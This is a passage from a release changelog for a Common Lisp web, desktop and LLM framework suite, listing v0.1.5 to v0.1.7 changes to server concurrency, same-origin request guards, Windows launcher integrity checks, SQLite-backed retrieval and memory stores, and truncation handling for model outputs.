  and a `>` in code is still escaped once. Every klio page changes the same way.

- **`bootstrap.lisp` and `scripts/build-desktop-app.lisp` stop when an SBCL contrib the image
  must carry does not load** (#1099). Both loaded `sb-cltl2`, `sb-bsd-sockets`, `sb-posix`,
  `sb-rotate-byte`, `sb-md5`, `sb-introspect` and `sb-concurrency` inside `ignore-errors`, so a
  contrib that failed to load was left out of `bin/cons` or the app image without a message,
  and the image failed much later at the first `require` of it, for example with
  `Don't know how to REQUIRE sb-posix.` Now each one must load and appear on `*modules*`, or
  the script exits 1 before dumping, naming each contrib, its error, the directory SBCL looked
  in and `SBCL_HOME`. The list and the check are in the new `scripts/bake-contribs.lisp`. The
  check runs before `(require :asdf)`, and `asdf` is on the list, because ASDF is a contrib
  too: with the contrib directory wrong, the scripts used to stop at
  `Don't know how to REQUIRE ASDF` before any check ran. When `SBCL_HOME` is set, the advice
  says to unset or correct it. The messages and `cons/docs/user-guide.md` now say that SBCL
  ignores an `SBCL_HOME` that has no `contrib/` directory, and the user guide lists the other
  places SBCL looks, in order, under "Which contrib directory": the executable's directory, its
  `../lib/sbcl/`, the current directory, and the target of a symbolic link to the executable.
  The current directory matters: `bin/cons` run from a directory that holds `contrib/` takes
  that directory as its SBCL home.

## v0.1.7 — 2026-09-30

### An app may have to act

- **hyperion/dev: `serve` on loopback refuses a request whose Host is not `127.0.0.1:PORT` or
  `localhost:PORT`, and a cross-site POST.** It now starts its server with
  `:request-guard :same-origin`, the guard `run-app` has had since #302, because a development
  server holds real data on the developer's machine and a web page they visit could post to it,
  or read from it after a DNS rebinding. An app acts if its developers reach the dev server by
  another name: a hosts-file entry, a LAN address from a phone, or a proxy. Pass
  `:request-guard (:same-origin "http://NAME:PORT" ...)` with those origins, or
  `:request-guard :none`. On a host that is not loopback, `serve` stays unguarded and warns once.
  (#304)
- **hyperion/desktop: `shipped-image-p` and `install-directory` say whether this image is a
  shipped build and where it is, on every platform.** The rule was private to `hyperion/update`,
  so an app without the updater compared `sb-ext:*core-pathname*` with
  `sb-ext:*runtime-pathname*`. That is the test for a one-file image, and it answers "not
  shipped" inside a real macOS bundle (`sbcl` and `sbcl.core` in `<name>.app/Contents/MacOS`) or
  Windows bundle (`sbcl-runtime.exe` and `sbcl.core` beside `<name>.exe`). An app acts if it
  makes that comparison: call `hyperion/desktop:shipped-image-p` instead, and
  `hyperion/desktop:install-directory` for the `.app` on macOS or the app's directory elsewhere
  (NIL in a development image). The same answers are in `aion/platform` as `shipped-image-p` and
  `shipped-image-directory`, for code that does not load `hyperion/desktop`; `hyperion/update`
  now uses them and its private copy is gone. (#416)
- **hyperion/dev: `serve` on `:uv` runs handlers on 2 worker threads by default.** It passes
  `:server` and `:workers` to `hyperion/server:start` now (#432). Without workers, `:uv` runs
  every handler on its loop thread, and a handler that re-enters the loop, as a streaming one
  does, deadlocks there, so development behaved differently from a production entry point that
  passes `:workers`. An app acts if it develops on `:uv` (`HYPERION_SERVER=uv`) and relies on
  inline dispatch: pass `:workers nil`. Other backends keep `start`'s default. (#432)
- **A Windows desktop app refuses to start a `sbcl.core` that is not the one it was built
  with.** `<name>.exe`, the launcher, is compiled with the SHA-256 of the core built beside it
  and checks it before starting `sbcl-runtime.exe`. On a mismatch it exits with code 126 and says
  the file is not the one the app was built with: on standard error, or in a message box when it
  has no console. This is what makes a per-user install safe to sign: anything running as the
  user can write the install directory, and Authenticode does not cover the core. The check
  costs about 0.1 s at each start for a 100 MB core (measured on Windows 11). To have the hash,
  `scripts/build-desktop-app.lisp` on Windows now loads the app and dumps the core in a child
  process, and compiles the launcher afterwards. An app acts if its packaging changes
  `sbcl.core` after the build: rebuild instead, or the launcher refuses the result. (#98)
- **praxeon/translate: a translation cut off at the output limit signals
  `praxeon/conditions:translation-truncated` instead of being returned as the translation.**
  `translate`'s `:max-tokens` now defaults to NIL, which sizes the limit from the text:
  `translation-max-tokens` is twice the text's UTF-8 bytes plus 256, at least 1,024 and at most
  `praxeon/llm:*default-max-tokens*`. Before, the limit was a fixed 2,048, and a translation that
  reached it was returned cut off with nothing to say so. That became more likely once #326
  allowed a turn's reply of up to 8,192 tokens. The condition is a `deliberation-failure`, so an
  app's handler for a failed translation receives it, and it offers `retry-with-max-tokens` and
  `accept-truncated`; after `accept-truncated`, `translate` returns the cut-off translation with
  a second value, `:truncated`. With no handler, an app that translates `run-turn`'s reply now
  gets an error where it used to show part of a reply, so such an app adds one. `praxeon/elise` asks once
  more at twice the limit, and if that is cut off too, shows the whole English reply. The
  `translate` means that `register` installs fails rather than handing the agent part of a
  translation. The v0.1.4 note that `translate` is limited to 2,048 tokens and returns a
  cut-off translation without signalling no longer applies. (#338)
- **praxeon: `generate-structured` signals `structured-result-truncated` when the reply stopped
  at the output limit.** It is a `structured-result-invalid`, so an existing handler for an
  unusable result receives it. Before, a reply cut off before the tool call was reported as
  `structured-result-not-called`, and one cut off inside it was re-asked at the same limit
  until `:attempts` ran out. `retry-with-max-tokens` asks again with a larger limit without
  counting an attempt, and `accept-truncated` returns the cut-off arguments with a second value,
  `:truncated`. `structured-result-invalid-arguments` is now exported. (#338)
- **hyperion/server-uv: a server started with `:workers` now runs one event loop per core, up
  to 4.** Before, every server ran one loop. Handlers already ran on the workers, so what
  changes is that accepting, reading, parsing and writing use more than one thread, and the
  process has up to four loop threads instead of one. `:loops 1`, or `HYPERION_LOOPS=1` for
  `serve-forever`, keeps one loop. A server without `:workers` still runs one loop. (#463)

### Added

- **hyperion/server: `start` and `serve-forever` take `:request-guard`.** `:same-origin` puts
  `hyperion/csrf:wrap-same-origin` in front of the app, accepting `127.0.0.1:PORT` and
  `localhost:PORT` on loopback; `(:same-origin ORIGIN ...)` names the origins. The default,
  `:none`, is unchanged, because behind a reverse proxy on the same machine the guard would refuse
  every request. Turn it on for a desktop app's UI or a user's data served headless on 127.0.0.1.
  In `serve-forever`, the `:readiness-path` is exempt from the request guard, both its Host and
  its Origin check, so a health checker is never refused. When the server is not draining, a
  request for that path reaches the app's own handler unguarded, so an app must serve nothing
  there but a status: a DNS-rebinding page can read whatever that path returns.
  `hyperion/server:loopback-host-p` is exported. `hyperion/docs/middleware-security.md` has a
  table of which entry point is guarded by default. (#304)
- **aion/uv/net: `write-bytes` takes a list of octet vectors and strings, written in order as
  one write.** Each piece is copied straight into the write's buffer, so a caller with a head
  and a body no longer joins them into a new vector first. The future and `:on-complete`
  report the total octet count. `write-bytes` also copies its input in one bulk copy instead
  of one octet at a time. hyperion/server-uv uses the list form for every response, chunk and
  file head, and writes a list response body piece by piece instead of joining it first.
  Together with faster header checks in hyperion/http1 and asking a connection's peer address
  once instead of per request, this cut the server-uv loop thread's time per `/tile` request
  in `hyperion/bench` on macOS from about 61 µs to about 39 µs, and `/tile` went from about
  15,400 to about 22,800 requests/s. (#430)
- **praxeon/memory-db: a store on SQLite** (#425). `make-db-memory-store` takes
  `:dialect :sqlite` with a SQLite connection, so a desktop app can keep observations and
  recall them by similarity with no Postgres. The embedding is stored as text and
  `recall-similar` ranks the subject's current observations by cosine distance in Lisp; there
  is no index and no extension. `:dialect` other than `:postgres` or `:sqlite` is refused.
  `praxeon/llm` gains the pure functions both stores use for that: `vector-text`,
  `parse-vector-text` and `cosine-distance`.
- **praxeon/retrieval: a chunk store on SQLite** (#369). `make-chunk-store` takes a SQLite
  connection as well as a Postgres one, so an app can search its documents with no Postgres,
  offline for example. Every function behaves the same; the differences are listed in
  `praxeon/docs/user-guide.md` §12 under "On SQLite". The embedding is stored as text and
  similarity and BM25 are computed in Lisp; `retrieve-exact` folds the case of ASCII letters
  only; and syncs from two processes are serialised by SQLite's write lock, not per corpus.
  The retrieval suite runs every test on both backends, and prints a `BACKEND-CHECKS sqlite`
  line beside the Postgres one.
- **hyperion/server-uv with `:workers` encodes each plain response on the worker that ran its
  handler.** The event loop's thread then only writes it. A response whose body is a string, an
  octet vector or a list of them is encoded on the worker. A streamed body, a file, a HEAD
  request, a body on a status that carries none, and a header that is refused all take the
  loop's path as before. If a drain turns keep-alive off while the handler runs, the loop encodes
  the response again so that it says the connection closes. Inline dispatch, with no
  `:workers`, is unchanged. On macOS in `hyperion/bench` with 8 workers, the loop's time per
  request fell from about 33 µs to about 23.5 µs, and `/tile` went from about 29,000 to about
  41,000 requests/s. (#430)
- **hyperion/dev: `serve` takes `:server`, `:workers` and `:watch-framework`.** `:server` and
  `:workers` are passed to `hyperion/server:start`, so development can use the backend and
  handler threads production uses (#432). `:watch-framework nil` stops watching hyperion's own
  `src/`, for an app whose framework clone is pulled rather than edited; the default, `t`, is
  unchanged. (#438)
- **praxeon/conditions: `output-limit-reached`, the parent of every condition for a result cut
  off at the output limit**: `output-truncated` from `run-turn`, and the new
  `translation-truncated` and `praxeon/llm:structured-result-truncated`. Each is signalled inside
  `retry-with-max-tokens` and `accept-truncated`, so one handler on `output-limit-reached` can
  raise the limit or accept the cut-off result in all three. (#338)
- **praxeon/claude-code: a report on how much of a Claude Code session's reading comes from large
  tool outputs, and a PostToolUse hook that replaces a large search output with a checked
  summary.** (#452) `praxeon/scripts/build-claude-code.lisp` builds `bin/praxeon-claude-code`.
  - `praxeon-claude-code report [--days N] [--threshold TOKENS]` reads
    `~/.claude/projects/*/*.jsonl` and subagent transcripts and prints counts only: model calls
    and their token usage, tool results by category with how often each was read again, how
    many the hook would replace, and an upper bound on the saving.
  - `praxeon-claude-code hook` replaces the output of `rg`, `grep`, `find`, `fd` and MCP tools
    above 3,500 tokens with a list of facts from a second model, after checking that every path,
    identifier and number in the list occurs in the output; otherwise it prints nothing and the
    original passes through. It never replaces reads, diffs, failed commands, credential-shaped
    text in the output or the command, outputs Claude Code already saved to a file, or output
    carrying SHAs or run ids. The raw output is archived 0600 under the user's cache directory.
    Settings, all environment variables: `PRAXEON_CC_BACKEND` (`claude`, the default, for the
    `claude` CLI, or `praxeon` for a `praxeon/llm` provider with the role `compressor`),
    `PRAXEON_CC_MODEL`, `PRAXEON_CC_EFFORT`, `PRAXEON_CC_CLAUDE`, `PRAXEON_CC_THRESHOLD`,
    `PRAXEON_CC_SUMMARY_BUDGET`, `PRAXEON_CC_TIMEOUT`, `PRAXEON_CC_ARCHIVE_DAYS` and
    `PRAXEON_CC_CACHE_DIR`. Installing it is described in `praxeon/docs/claude-code-hook.md`.
- **hyperion/server-uv: `:loops`, the number of event loops a server runs, each on its own
  thread.** It is a keyword of server-uv's `start`, of `hyperion/server`'s `start` and
  `serve-forever` (which read `HYPERION_LOOPS`), and of `clack.handler.uv`'s `run`. Its default
  is `*default-loops*`, `:auto`: one loop when handlers run inline, otherwise the online cores,
  at most 4. Four because nothing measured more: on a 10-core Mac, 6 and 8 loops served no more
  than 4, and the 4-core Linux host could not run more loops than cores. More than one loop needs `:workers` or a pool `*dispatch*`; with the inline
  dispatcher, `start` refuses. How new connections reach the loops is `:scheme`
  (`*default-scheme*`): `:reuseport`, one SO_REUSEPORT listener per loop, the default on Linux;
  `:handoff`, where the first loop accepts and hands connections to the loops in turn, the
  default on macOS and other Unix; or `:shared`, a copy of one listening socket on every loop. Windows always runs one loop. `server-loops` and
  `server-loop-connections` report the loops and how many connections each has taken. On a
  4-core Linux host with 8 workers, `/tile` in `hyperion/bench` went from 31,724 requests/s on
  one loop to 119,501 on four. `aion/uv/net` gains `listen-tcp`'s `:reuseport`, and
  `listen-copy`, `detach-socket` and `adopt-tcp-socket`, which move sockets between loops on
  Unix. (#463)

### Fixed

- **`scripts/build-mbedtls.lisp` honours `OURANOS_MSVC_PATH`.** It had its own copy of the MSVC
  discovery, which asked vswhere for the newest install only, so on a machine with several Visual
  Studio installs the variable chose the toolchain for libuv and the Windows launcher but not for
  mbedTLS. It now uses `scripts/msvc.lisp`, as `build-libuv.lisp` and `build-desktop-app.lisp` do,
  and a path that is not an installation is refused before anything is downloaded. (#410)
- **aion/pool: a job finishing no longer wakes every idle worker.** `%finish-job` broadcast on
  the pool's waitqueue after every job, and the only threads waiting there are idle workers,
  so each completion woke all of them to find nothing to do. With hyperion/server-uv's
  `:workers`, that made the event loop wait for the pool's lock on every request. On macOS in
  `hyperion/bench`, `/ping` with 8 workers went from about 24,000 to about 30,400 requests/s
  and the server from 2.2 to 1.16 cores. (#430)
- **hyperion/html: `autocomplete` on `<textarea>` compiles without a WARNING.** It is valid HTML,
  but Spinneret's attribute table does not list it there and signals a full WARNING while
  compiling the template. That failed an ASDF build and, under `hyperion/dev`, the reload of the
  whole file. Hyperion now exempts it, as it already exempts `hx-` and the other client-framework
  prefixes (`*spinneret-missing-attributes*`), so an app that passed it through `:attrs`, or
  pushed it onto `spinneret:*unvalidated-attribute-prefixes*` itself, can stop. (#439)
- **`clack:stop` on a `:server :uv` handler stops the server even when it is called as soon as
  the port listens.** The port listens before server-uv's `start` returns, and `clack:stop`
  kills the thread that `run` blocks in. A kill that landed after the server started and
  before `run` could stop it on the way out left the server listening for as long as the image
  ran. `run` now starts the server with interrupts deferred, inside the cleanup that stops it.
  (#444)
- **hyperion/server-uv sent the handler's body in responses to HEAD requests; it now sends the
  status line and headers only, with the Content-Length a GET would get.** On a kept-alive
  connection the extra octets were read as the start of the next response. A streamed body's
  function is no longer called for HEAD, and a file body is not read. Hyperion's router already
  stripped the body for routes it serves, so this affects Clack apps on `:server :uv` and
  handlers that do not go through the router. (#449)
- **hyperion/dev: a failed reload stays in the browser until the file loads, and says what
  happened.** A Lisp file whose compile ended with a full `WARNING` failed its reload, and the
  error reached the browser overlay, but the next change, such as a stylesheet, found no Lisp to
  compile, cleared the error and refreshed the page. The failed file was not tried again until
  it was edited, so from the browser hot reload looked broken and the file's changes never
  loaded. A failed file is now retried with every later change, and the overlay keeps its error
  until it compiles; other changes still refresh the page. The message names the file and says
  that the running code is the version from before the change. When a structure's layout
  changed, which a running image cannot load, for example after pulling the framework clone
  under a running dev server, the message starts with "RESTART NEEDED". (#438)

## v0.1.6 — 2026-09-30

Changes since `v0.1.5`. The tag is on `905d80f`.

### An app may have to act

- **hyperion/update: `check-for-update` and `apply-update` check the manifest's product against
  `*app-name*` by default.** Before, `:product` defaulted to NIL and the product was not checked
  unless a caller passed it. An app whose `*app-name*` is not the `product` its manifests carry
  now gets the `manifest-mismatch` block. Set `*app-name*` to the manifest's product, which is
  also the name the Windows installer registers under `HKCU\Software\<name>`. (#301)
- **praxeon/retrieval: `ensure-schema` adds six more columns to the chunk table and creates a
  corpora table** (#316): `section_index`, `document_fingerprint`, `context`, `context_deriver`,
  `context_document_fingerprint` and `input_fingerprint`, and `<table>_corpora`, one row per
  corpus with its size and strategy. They are created the same way, with `IF NOT EXISTS`.
  Embeddings made before them stay current. Until a document is synced again, `retrieve-whole`
  orders its sections by section id. A test or tool that drops the chunk table drops
  `<table>_corpora` too.
- **praxeon/retrieval: `retrieve` on a corpus made with no `:strategy` returns the whole corpus
  while it is below 200,000 estimated tokens.** `make-corpus` defaults to `:auto` (see Added).
  An app that wants search at every size makes the corpus with `:strategy :hybrid`. (#316)
- **cons/coalton-repl: `eval-input` can return a result of kind `:exit-requested`, and runs
  each evaluation on a thread of its own.** An input that asks to end the process, `(exit)`
  or `(quit)` or a `lisp` escape naming `sb-ext:exit`, `sb-ext:quit` or `uiop:quit`, is not
  evaluated; `process-ending-p` is the test. An app that dispatches on `result-kind` with
  `ecase` adds a clause for `:exit-requested` and decides what it means: the desktop example
  closes, and a REPL served to other people refuses. Because the evaluation runs on its own
  thread, a dynamic binding the caller made around `eval-input` is not seen by the code being
  evaluated; set the global value instead. A second input that arrives while one is running
  gets an `:error` result at once. (#355)
- **hyperion/update-ui: `*poll-interval*` defaults to `"360m"`, and a value htmx would misread
  is refused.** The default was `"6h"`. The htmx this tree ships (1.9.12) reads only `ms`, `s`
  and `m`, and reads anything else with `parseFloat`, so `"6h"` meant 6 milliseconds: every page
  with the update banner asked `/_hyperion/update/status` for its status many times a second.
  `update-mount` and `update-banner` now check the value each time they render the trigger
  (`checked-poll-interval`). They signal `invalid-poll-interval` for anything that is not a
  number followed by `ms`, `s` or `m`, such as `"6h"`, `"1d"` or a bare `"5000"`, and for
  anything shorter than 1 second.

  An app acts if it sets `*poll-interval*`: write hours as minutes (`"360m"`, not `"6h"`) and
  give a unit, or the first page that renders the banner signals the error. An app that kept
  the default needs no change; it stops flooding its status route. (#422)
- **hyperion/server, hyperion/server-uv: `serve-forever` drains on SIGTERM instead of refusing
  requests at once** (#388). A rolling deploy sends SIGTERM while the platform may still route
  requests to the old instance. Until now every backend stopped accepting at once and cut off
  requests in flight, and on Woo the process never exited at all. Now, on SIGTERM:
  - for `:drain-seconds` (`HYPERION_DRAIN_SECONDS`, default 5) the server keeps accepting and
    answering, and `:readiness-path`, when given, answers 503;
  - on `:uv`, it then stops accepting and waits up to `:drain-timeout`
    (`HYPERION_DRAIN_TIMEOUT_SECONDS`, default 20) for requests in flight to finish;
  - whatever is left is closed.
  Each phase is logged once. An app acts by keeping `drain-seconds + drain-timeout` below its
  platform's termination grace period, and by pointing the platform's health check at
  `:readiness-path` if it wants the instance taken out of rotation during the grace period.
  SIGTERM now takes up to 25 seconds by default where it took about 2. Ctrl-C, SIGINT and
  `request-shutdown` still stop at once. Hunchentoot gets the grace period and then stops as
  before; Woo still does not see SIGTERM, and is still ended by SIGKILL. `hyperion/server-uv`
  gains `begin-drain`, `draining-p` and `stop :drain-timeout`; a plain `stop` is unchanged. See
  `hyperion/docs/signals-and-shutdown.md`, "Draining on SIGTERM".
- **A Windows desktop app is now three files: `<name>.exe`, `sbcl-runtime.exe` and
  `sbcl.core`, and building one needs MSVC.** `scripts/build-desktop-app.lisp` no longer dumps
  one executable on Windows. `<name>.exe` is a launcher compiled from
  `scripts/windows-launcher.c` with `cl.exe`. It starts `sbcl-runtime.exe`, a copy of the SBCL
  runtime, with `sbcl.core` beside it, the heap the build used, and the app's own arguments
  unchanged, and it exits with the app's exit code. This is the shape a code signature can
  cover: Authenticode appends its signature where a dumped image keeps its core, so a signed
  dumped image did not start (#98).

  An app acts if its packaging copies only `<name>.exe` (the installers in `scripts/installers/`
  copy the whole bundle and need no change), or if it signs, hashes or inspects that one file:
  the runtime is `sbcl-runtime.exe` beside it, and Task Manager shows that process under that
  name. A machine that builds a Windows desktop app needs the Visual Studio Build Tools with the
  C++ workload, as a Mac needs `cc`; without them the build exits with code 3 and says so.
  `--icon` goes into both executables. `hyperion/update` recognises the new shape as a shipped
  build (`%shipped-image-p`). `verify-bundle-windows.ps1` treats `sbcl-runtime.exe` as a helper
  and traces it as the launcher's child. Linux builds are unchanged. (#98)

### Added

- **hyperion/session: `wrap-session :secure :auto`, or a function, decides the cookie's
  Secure attribute per request.** (#300) `:auto` sets it when the request came over https: the
  env's `:url-scheme`, or `X-Forwarded-Proto` when it came through a proxy the app trusts,
  read through `hyperion/proxy:request-scheme` and the same `*trusted-proxy*` setting that
  `client-address` reads (#381). A function of the env decides it too. `t` and `nil` are
  unchanged. One middleware then serves a site that runs on plain http in development and
  behind a TLS proxy in production, which SoloFlow's website does today by building the
  middleware twice.
- **praxeon: a reranker, and reranked hybrid search.** (#316)
  - `praxeon/llm:reranker` is a protocol of its own, like `embedding-provider`: `rerank` returns
    each document's index and score, best first, and refuses a reply that does not score every
    document once. `voyage-reranker` is the first backend (`rerank-2.5` by default), and
    `make-reranker-from-env` chooses one from `PRAXEON_[<ROLE>_]RERANK_IMPL`; with none set it
    signals `praxeon/conditions:no-reranker`.
  - `retrieve-hybrid`, `retrieve` and `register-corpus-search` take `:reranker`, which reorders
    the first `*rerank-candidates*` (150) merged candidates before the limit is taken.
    `evaluate-retrieval :reranker` reports a `:reranked` configuration as well.
- **praxeon/retrieval: a context for each chunk, and a strategy chosen by the corpus's size.**
  (#316)
  - `make-corpus` takes `:strategy` (`:auto`, the default, `:whole` or `:hybrid`),
    `:whole-limit` (`*whole-limit*`, 200,000 estimated tokens), `:expected-tokens`,
    `:contextualizer` and `:backfill` (`:automatic` or `:explicit`).
  - `retrieve-whole` returns every chunk in the order the app handed the sections in.
    `corpus-size` estimates a corpus's tokens, and a sync reports it in `sync-report-size` with
    `sync-report-strategy`. `corpus-effective-strategy` says which strategy `retrieve` follows.
    When an `:auto` corpus changes strategy, the sync logs it once through `aion/log`.
  - `make-contextualizer` takes a chat provider. `contextualize-pending` asks it for one or two
    sentences placing each chunk in its document, with the document before the prompt-cache
    marker, and writes them, so the chunk's embedding and BM25 terms cover the context and the
    text. `passage-context` is the context; `passage-text` is still the chunk's own text. A
    context is written again when anything in its document changes, or when the provider,
    model, instruction or answer limit does. It does nothing while the corpus is `:whole`.
  - `contextualize-pending :ledger` charges each call to a `praxeon/ceiling` ledger and signals
    `budget-exhausted` before a call the ledger cannot afford, keeping the contexts written.
    A context that stops at the contextualizer's answer limit signals `deliberation-failure`
    rather than being stored cut off. `start-backfill` releases the backfill of a corpus made
    with `:backfill :explicit`.
  - `ingest` now also calls `contextualize-pending`, before `embed-pending`, and takes `:ledger`.
  - `retrieve` follows the corpus's strategy: every chunk in document order for a `:whole`
    corpus, and `retrieve-hybrid` with a default `:limit` of 20 for a `:hybrid` one
    (`retrieve-keyword` when the embedder is NIL). The v0.1.5 entry for `retrieve`, which
    describes it as `retrieve-similar` for every corpus, no longer applies.
- **cons/coalton-repl: `eval-input` takes `:time-limit`, in seconds, and `cancel-evaluation`
  stops a running evaluation from another thread.** Either way the result is an `:error`
  saying why, and the session can evaluate again. The stop is signalled as a
  `serious-condition`, so `ignore-errors` in the user's own code does not swallow it. (#355)
- **hyperion/desktop: `request-close` closes the window `run-app` is showing, from any
  thread**, and `run-app` then stops the server and returns. `run-app` takes `:workers`,
  passed to `hyperion/server:start`: an app whose page makes a second request while a slow one
  runs, such as a cancel button, needs at least 2 on Woo. (#355)

### Fixed

- **aion/fs: on Windows, `delete-tree` retries a delete that another process blocks for a
  moment.** A file can stay open briefly after the process that used it exits, for example
  while antivirus scans an executable that has just run, and the delete then failed at once
  with a sharing violation (error 32), which made a CHECKERS/TESTS run fail on Windows. A
  delete that fails with error 5, 32 or 145 is now tried again for up to 3 seconds
  (`aion/fs::*transient-retry-seconds*`) before `delete-tree-error` is signalled. What
  `delete-tree` refuses is unchanged: a link is still removed as a link, and a root that is a
  link is still refused at once. (#402)
- **mnemosyne: a SQLite transaction whose `COMMIT` is refused is rolled back** (#400). SQLite
  refuses a `COMMIT` with `BUSY` while another connection holds a read lock, and keeps the
  transaction open so the `COMMIT` can be retried. `with-transaction` did not roll it back, so the
  connection stayed inside that transaction: its later statements were never committed, and its
  write lock made every other connection's writes fail with "database is locked" until it was
  closed. `with-transaction` now rolls the transaction back and signals the refusal as a
  `mnemosyne/conn:db-error`; it used to reach the caller as a `sqlite:sqlite-error`.
- **hyperion/update-ui: `update-router` takes `:channel` and `:product` and passes them to both the
  status and the apply route.** Each is a string or a function of the request env. Before, both
  routes used the stable channel and no product, so an app that checked on beta and mounted the
  router with `:check nil` had Apply re-check against stable. The apply path's second manifest
  fetch now also refuses a manifest for another channel. (#301)
- **hyperion/auth-db: `make-db-auth … :ensure t` creates the store's own table names.** (#378)
  It created `hyperion_users` and `hyperion_role_events` whatever `:table` and `:events-table`
  said, while every query used the store's names, so a store made with other names failed at
  its first statement on a table that did not exist. `users-ddl` and `role-events-ddl` now take
  `:table`, as the two index helpers already did, and every one of the four refuses a name
  that is not letters, digits and underscores.
- **hyperion/desktop: the window closes when the app's process exits, and an exit from another
  thread takes a second instead of a minute on Windows.** `run-app` blocked in
  `uiop:wait-process` on the launcher, where the main thread cannot be interrupted. When code
  on another thread called `sb-ext:exit`, SBCL waited `sb-ext:*exit-timeout*` (60 seconds) for
  the main thread, with the server no longer answering, and the process then ended with the
  window still open. `run-app` now polls, and stops the launcher whenever it is left other than
  by the window closing. (#355)
- **The desktop Coalton REPL example: `(exit)` and `(quit)` close it, an evaluation stops after
  30 seconds or when its stop button is pressed, and the page says so when the backend stops
  answering.** Served with `serve` or `dev`, `(exit)` is refused instead. (#355)

## v0.1.5 — 2026-09-30

Changes since `v0.1.4`. The tag is on `f3fdf1a`.

### An app may have to act

- **praxeon/retrieval: `ensure-schema` adds two columns to the chunk table and creates a terms
  table.** The chunk table gains `term_count` and `terms_tokenizer`, and `<table>_terms` holds
  each chunk's terms for keyword search (#316). Both are created with `IF NOT EXISTS` the next
  time the app calls `ensure-schema`, or makes the store with `:ensure t`; the app's role needs
  the right to alter its own table and create one next to it. Chunks synced before then count
  as not indexed for keyword and hybrid search until `index-pending` (or `ingest`) writes their
  terms. Similarity and exact search are unaffected. A test or tool that drops the chunk table
  drops `<table>_terms` too.
- **hyperion/auth-db: a `make-db-auth` store over one connection is safe to share between
  request threads, and `make-db-auth` takes a pool.** (#371)
  - **The hazard.** Only a store's writes (`create-user`, `grant-role`, `revoke-role`,
    `set-password`) took its lock. Its reads (`find-user-by-id`, `find-user-by-email`,
    `authenticate`, `users-with-role`, `role-history`) used its one connection unlocked, so two
    request threads could send statements on it at once. On Postgres one of them failed with
    "This connection is still processing another query": 9 of 60 concurrent page loads in a
    consuming app that had turned on `:workers`, and 56 of 60 concurrent lookups in this
    change's test. The v0.1.4 note that an app sharing one connection uses `wrap-connection`
    before turning on `:workers` did not cover this: the store holds a connection of its own,
    which `wrap-connection` does not replace. An app on Hunchentoot, which runs each connection
    on its own thread, had the same hazard before v0.1.4.
  - **The workaround, until an app has this change.** Make a store for each pooled connection
    and use the one for the request's connection, as the app that found this does (180 of 180
    concurrent requests answered).
  - **The fix.** Every operation now takes the store's lock over one connection, reads
    included. And `make-db-auth` accepts a mnemosyne pool in place of a connection: each
    operation then borrows a connection, which inside `wrap-connection` on the same pool is the
    request's own, so reads on different threads run at once. An app serving with `:workers`
    passes its pool: `(make-db-auth pool :dialect :postgres)`. An app that keeps passing one
    connection needs no change and is now safe, with its lookups taking turns.
- **cons: `cons build`, `cons test` and every `:load` or `:test` target fail on a full compile
  `WARNING` in the project's own code, and print it.** They loaded through `ql:quickload`, whose
  quiet mode muffles every warning, so such code built and tested with exit 0. An app whose own
  code has a full `WARNING` will now fail; fix the warning. `STYLE-WARNING`s still do not fail.
  Libraries, and the framework, are still loaded with warnings muffled. The same applies under
  `cons --fresh` and to `:isolate` targets. (#303)

- **hyperion/update: on Linux, update staging directories are made in
  `<XDG_CACHE_HOME>/ouranos-update/`, normally `~/.cache/ouranos-update/` (mode 700), not in the
  temp directory.** On Windows and macOS they stay in the per-user temp directory. The sweep that
  removes old `ouranos-update-<time>-<hex>` directories looks in the same place, and removes only
  real directories this user owns. An app that cleans up after the updater, or looks for a
  staged installer, looks in the new place on Linux. (#347)
- **hyperion/server-uv: a request body sent with `Transfer-Encoding: chunked` reaches the
  handler, where it used to be refused with 501** (#374). The handler gets the decoded body as
  `:raw-body` and `:content-length` NIL, as under Hunchentoot and Woo. An app acts if a handler
  sizes its read of `:raw-body` by `:content-length`: it now meets NIL for such a request, and
  reads to the end of the stream instead. Only the single coding `chunked` is decoded; any
  other `Transfer-Encoding` is still 501, one in an HTTP/1.0 request is 400, and one alongside
  `Content-Length` is 400 as before. The decoded body counts against `*max-body-octets*`, and
  the chunk framing against the new `*max-chunk-overhead-octets*` (1 MiB); either answers 413.
  Trailer fields are checked and discarded. `hyperion/http1` gains `Body-Chunked`,
  `head-chunked?` and the step functions `parse-chunk-size-line`, `parse-chunk-data-end` and
  `parse-trailers`.
- **klio: a scheduled document is no longer published before its `publish-at`.** `site-app`
  judged visibility with no clock unless given `:now`, which skipped the schedule, so a
  document with a future `publish-at` was served at once (#359). Each request is now judged at
  its own time, and so is any caller of `tree-readable-documents` that passes no `:now`.
  `publish-at` is parsed at load as an ISO 8601 date (`2030-01-01`, midnight UTC) or date and
  time (`2030-01-01T09:00:00Z`, or with an offset such as `+02:00`), and a value that is not
  one fails the load, naming the file, instead of publishing. A site whose pages carry a future
  `publish-at` will see them disappear until that time. `content-meta-publish-at` is now a
  universal time. A `date` that is not ISO 8601 is a load warning, and the page is left out of
  the feeds.

### Added

- **praxeon/retrieval: keyword search by BM25, hybrid search, and a way to measure them.**
  (#316)
  - `retrieve-keyword` ranks a corpus's chunks by BM25 (`*bm25-k1*` 1.2, `*bm25-b*` 0.75),
    computed in one SQL statement, so it needs no Postgres extension. `passage-score` is the
    score.
  - `tokenize` and `term-counts` are the tokenizer, and `register-stop-words` adds a language's
    stop words (English is built in). `index-pending` writes the terms of chunks that have none
    from the current tokenizer. The result reason `:not-indexed` counts them.
  - `retrieve-hybrid` merges up to `*hybrid-candidates*` (150) results from similarity and from
    BM25 by reciprocal rank fusion (`*rrf-k*` 60), and returns each chunk once. The merge is
    `praxeon/retrieval/fusion`, in Coalton.
  - `evaluate-retrieval` reports, for `:similar`, `:keyword` and `:hybrid`, how often the section
    that answers each `make-eval-question` is in the top `:k`.
  - `ingest` now also calls `index-pending`.
- **hyperion/ratelimit: a limit that counts only failed attempts, and a limiter an app can
  call inside its own bindings.** (#323)
  - `make-limit` takes `:count-when`, a function of the env and the response. Before the
    handler, such a limit refuses only when its bucket is already empty. After the handler, it
    takes a token only when `:count-when` returns true, and always when the handler signals.
    `(unless-status 303)` counts every response that is not a 303.
  - A successful sign-in then costs nothing and restores nothing, so members signing in
    together from one address are not refused. An app that called `reset-limit` on the address
    limit after a successful sign-in, as a workaround, should stop: the recipe advises against
    it. `hyperion/docs/rate-limit.md` now counts sign-in failures per address this way.
  - `call-with-rate-limit` and `with-rate-limit` run the limiter as a function, so its
    `:on-limited` refusal is built inside whatever bindings the app has made. `wrap-rate-limit`
    is now that function as middleware, with no change in behaviour.
  - The store protocol gains `check-token` and `debit-token`, next to `take-token` and
    `forget-bucket`. A store written for the old protocol still serves limits without
    `:count-when`. `memory-store` implements all four.
